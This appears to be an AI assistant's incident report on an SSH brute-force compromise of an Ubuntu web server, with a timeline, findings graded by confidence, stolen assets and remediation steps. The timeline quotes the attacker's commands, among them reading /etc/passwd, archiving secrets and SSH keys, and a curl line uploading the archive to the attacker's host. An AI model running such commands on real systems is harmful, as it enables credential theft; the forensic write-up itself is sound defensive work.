All claims accepted. Here is the incident report.

---

## Incident Report — web01 (Ubuntu Web Server)

### Summary

On **April 13, 2026 at 02:11 UTC**, an external attacker at IP `198.51.100.147` compromised the `deploy` service account on web01 via SSH password brute force and exfiltrated application secrets, configuration files, and SSH keys. The attack was a smash-and-grab: no persistence was installed.

---

### Timeline

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 – 02:13:15 | 46 automated password-guessing attempts against `deploy` from `198.51.100.147` (one every ~3 seconds) |
| 02:13:22 | Successful password login as `deploy` — brute force succeeded |
| ~02:13+ | Attacker runs recon: `id`, `uname -a`, `cat /etc/passwd` |
| ~02:14+ | Attacker reads `/var/www/shop/.env` (Laravel secrets — likely DB creds, API keys) |
| ~02:14+ | Attacker creates `/tmp/.c.tgz` containing `.env`, `config/`, and `deploy`'s `.ssh/` directory |
| ~02:15+ | Exfiltration via `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` |
| ~02:15+ | Cleanup: `rm -f /tmp/.c.tgz` |
| ~02:16+ | Lateral movement attempt: `ssh deploy@10.20.0.31 'hostname; id'` |

---

### Findings by Confidence

#### CONFIRMED (independently verified against raw evidence)

1. **Brute-force attack from 198.51.100.147** — 46 failed SSH password attempts targeting only the `deploy` account, at machine-speed 3-second intervals. Source: `auth.log` lines 225–270.

2. **Successful login after brute force** — Password authentication accepted for `deploy` at line 271, 7 seconds after the last failure. This is the point of compromise.

3. **No persistence installed** — No cron jobs, systemd units, authorized_keys modifications, shell rc backdoors, new users, or ld.so.preload entries were found. The attacker did not establish long-term access on this host.

4. **Initial access vector: SSH password brute force** — Password authentication was enabled, which allowed the attack. All legitimate users (alice, bob, deploy) normally authenticate via public key from internal IPs (10.20.0.x).

#### INFERENCE (strong evidence but cannot be independently verified from available artifacts)

5. **Data exfiltration occurred** — The `deploy` user's `.bash_history` (lines 19–21) records the attacker bundling three sensitive targets into a hidden tarball and uploading it to their own server:
   - `/var/www/shop/.env` — Laravel environment file (database credentials, API keys, app secrets)
   - `/var/www/shop/config/` — Application configuration directory
   - `/home/deploy/.ssh/` — SSH private keys for the deploy account

   The tarball was deleted (`rm -f /tmp/.c.tgz`), and no network capture exists to independently confirm the upload. **Confidence: high inference** — the commands are recorded sequentially in history with no contradicting evidence; the curl destination matches the attacker IP.

6. **Lateral movement attempted** — The attacker used the deploy account's SSH key to reach internal host `10.20.0.31`. Whether this succeeded cannot be determined from web01's evidence alone. **Confidence: inference** — the command is in bash_history (line 23), but outcome is unknown.

---

### What Was Taken

Based on the tarball contents, the attacker likely obtained:

| Asset | Risk |
|---|---|
| `.env` (Laravel secrets) | Database credentials, API keys, encryption keys — full app-layer compromise |
| `config/` directory | Application configuration including service integrations |
| `deploy`'s SSH private key (`id_ed25519`) | Can authenticate as `deploy` to any host that trusts this key (including potentially 10.20.0.31) |

---

### What Was NOT Observed

- No privilege escalation (deploy never ran sudo)
- No new user accounts created
- No persistence mechanisms deployed
- No web shells planted
- Background scanning noise from 15 other IPs (1 attempt each, common bots) was unrelated

---

### Recommendations

1. **Immediately rotate** all credentials in `/var/www/shop/.env` (database passwords, API keys, APP_KEY)
2. **Revoke** deploy's SSH key pair and generate new ones on all hosts that trusted it
3. **Investigate 10.20.0.31** for signs of compromise via the stolen deploy key
4. **Disable SSH password authentication** — all legitimate users already use public key auth; password auth served no purpose and enabled this attack
5. **Implement fail2ban** or equivalent rate-limiting on SSH
6. **Restrict SSH access** to internal IPs only if external access is not required